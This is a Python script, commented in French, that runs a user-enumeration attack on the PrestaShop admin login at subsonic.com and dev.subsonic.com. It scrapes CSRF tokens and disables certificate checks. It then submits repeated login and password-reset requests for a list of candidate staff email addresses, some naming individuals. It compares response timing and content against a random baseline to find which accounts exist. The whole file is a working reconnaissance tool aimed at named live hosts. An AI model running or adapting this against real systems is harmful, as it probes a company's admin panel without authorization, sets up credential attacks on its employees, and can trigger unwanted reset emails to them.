#!/usr/bin/env python3
# i14506 — oracle d'existence de comptes employes sur le BO PrestaShop /admin2026
# Compare, par connexion HTTP persistante, le temps de traitement + la reponse
# entre un email INEXISTANT (baseline) et des emails candidats.
import ssl, time, re, json, http.client, statistics, sys, random, string

UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE

CANDIDATES = [
    'epernelle@subsonic.fr', 'epernelle@subsonic.com', 'contact@subsonic.fr',
    'contact@subsonic.com', 'admin@subsonic.fr', 'admin@subsonic.com',
    'sav@subsonic.fr', 'sav@subsonic.com', 'commande@subsonic.fr', 'commandes@subsonic.fr',
    'webmaster@subsonic.fr', 'postmaster@subsonic.fr', 'info@subsonic.fr',
    'facturation@subsonic.fr', 'city@subsonic.com', 'ddraper@subsonic.com',
    'cszjason@subsonic.com', 'tech@202-ecommerce.com',
]

def rand_email():
    r = ''.join(random.choice(string.ascii_lowercase) for _ in range(10))
    return 'zz-no-such-%s@subsonic.com' % r

def one_host(host, port, scheme):
    out = {'host': host, 'port': port, 'scheme': scheme}
    try:
        conn = http.client.HTTPSConnection(host, port, timeout=25, context=CTX) if scheme == 'https' else http.client.HTTPConnection(host, port, timeout=25)
        # 1) GET login page
        conn.request('GET', '/admin2026/index.php/login', headers={'User-Agent': UA, 'Accept': 'text/html'})
        r = conn.getresponse(); body = r.read().decode('utf-8', 'replace')
        hdrs = r.getheaders()
        cookies = []
        for k, v in hdrs:
            if k.lower() == 'set-cookie':
                cookies.append(v.split(';')[0].strip())
        cookie = '; '.join(cookies)
        m = re.search(r'name="_token" value="([^"]+)"', body)
        token = m.group(1) if m else ''
        mr = re.search(r'name="request_password_reset\[_token\]" value="([^"]+)"', body)
        rtok = mr.group(1) if mr else ''
        out['get'] = {'code': r.status, 'len': len(body), 'token': bool(token), 'rtok': bool(rtok), 'cookies': [c.split('=')[0] for c in cookies]}
        if not token:
            out['err'] = 'no token'; return out

        def post(email, pw, path='/admin2026/index.php/login'):
            b = ('email=%s&passwd=%s&submit_login=1&_token=%s' % (email, pw, token)).encode()
            t0 = time.time()
            conn.request('POST', path, body=b, headers={
                'User-Agent': UA, 'Content-Type': 'application/x-www-form-urlencoded',
                'Cookie': cookie, 'Referer': '%s://%s/admin2026/index.php/login' % (scheme, host)})
            rr = conn.getresponse()
            txt = rr.read().decode('utf-8', 'replace')
            dt = (time.time() - t0) * 1000.0
            loc = rr.getheader('Location') or ''
            sc = [v.split(';')[0] for k, v in rr.getheaders() if k.lower() == 'set-cookie']
            return {'code': rr.status, 'ms': round(dt, 1), 'len': len(txt), 'loc': loc[:80], 'sc': [s.split('=')[0] for s in sc]}

        base_email = rand_email()
        # warm-up (premiere requete apres GET)
        post(base_email, 'Xq7!zR2#m')
        samples = {}
        all_emails = [base_email] + CANDIDATES
        for em in all_emails:
            samples[em] = []
        rounds = 4
        for it in range(rounds):
            for em in all_emails:
                samples[em].append(post(em, 'Xq7!zR2#m'))
        res = {}
        for em in all_emails:
            times = [s['ms'] for s in samples[em]]
            codes = sorted(set(s['code'] for s in samples[em]))
            locs = sorted(set(s['loc'] for s in samples[em]))
            res[em] = {'med': round(statistics.median(times), 1), 'min': min(times), 'max': max(times),
                       'codes': codes, 'locs': locs, 'lens': sorted(set(s['len'] for s in samples[em]))}
        out['samples'] = res
        out['baseline_med'] = res[base_email]['med']
        for em in CANDIDATES:
            res[em]['delta'] = round(res[em]['med'] - out['baseline_med'], 1)

        # 3) reset password endpoint — comparaison existant vs inexistant
        def reset(email):
            b = ('request_password_reset[email_forgot]=%s&request_password_reset[buttons][submit_login]=1&request_password_reset[_token]=%s' % (email, rtok)).encode()
            t0 = time.time()
            conn.request('POST', '/admin2026/index.php/request-password-reset', body=b, headers={
                'User-Agent': UA, 'Content-Type': 'application/x-www-form-urlencoded',
                'Cookie': cookie, 'Referer': '%s://%s/admin2026/index.php/login' % (scheme, host)})
            rr = conn.getresponse(); txt = rr.read().decode('utf-8', 'replace')
            dt = (time.time() - t0) * 1000.0
            return {'code': rr.status, 'ms': round(dt, 1), 'len': len(txt), 'loc': (rr.getheader('Location') or '')[:80],
                    'haserr': ('alert-danger' in txt or 'erreur' in txt.lower())}
        if rtok:
            rst = {}
            for em in [base_email] + CANDIDATES[:8]:
                rst[em] = [reset(em) for _ in range(2)]
            out['reset'] = {em: {'codes': sorted(set(x['code'] for x in v)), 'lens': sorted(set(x['len'] for x in v)),
                                 'ms': [x['ms'] for x in v]} for em, v in rst.items()}
    except Exception as e:
        out['err'] = '%s: %s' % (type(e).__name__, e)
    return out

if __name__ == '__main__':
    res = []
    res.append(one_host('subsonic.com', 443, 'https'))
    res.append(one_host('dev.subsonic.com', 80, 'http'))
    print('=== RESULT JSON ===')
    print(json.dumps(res, indent=1))
    print('=== END ===')